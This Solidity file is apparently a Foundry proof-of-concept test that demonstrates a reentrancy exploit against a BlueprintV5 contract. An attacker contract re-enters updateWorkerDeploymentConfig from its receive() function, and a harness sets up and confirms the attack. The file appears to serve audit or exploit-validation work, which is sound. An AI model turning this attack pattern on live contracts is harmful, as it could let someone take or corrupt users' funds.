// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../src/BlueprintV5.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract ReentrantOwner_9114_L11_r1 {
    BlueprintV5 public blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reenterCount;
    bool public attacking;

    constructor(BlueprintV5 _bp, address _token) {
        blueprint = _bp;
        token = _token;
    }

    function approveToken() external {
        IERC20(token).approve(address(blueprint), type(uint256).max);
    }

    function createAgent(bytes32 _projectId, string memory base64Proposal, string memory serverURL) external {
        projectId = _projectId;
        requestID = blueprint.createAgentWithToken(_projectId, base64Proposal, address(0), serverURL, token);
    }

    function attack() external {
        attacking = true;
        (bool ok,) = address(blueprint).call{value: 2 ether}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                token, projectId, requestID, "config"
            )
        );
        ok;
    }

    receive() external payable {
        if (attacking && reenterCount < 2) {
            reenterCount++;
            blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant");
        }
    }
}

contract Exploit_9114_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        ReentrantOwner_9114_L11_r1 attacker = new ReentrantOwner_9114_L11_r1(blueprint, address(mockToken));
        _attacker(address(attacker));
        _measureToken(address(mockToken));

        mockToken.mint(address(attacker), 1000e18);
        vm.deal(address(attacker), 10 ether);
        attacker.approveToken();

        bytes32 pid = keccak256("project1");
        attacker.createAgent(pid, "proposal", "server");
        bytes32 rid = attacker.requestID();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, rid);

        attacker.attack();

        assertGt(attacker.reenterCount(), 0, "reentrancy did not occur");
    }
}
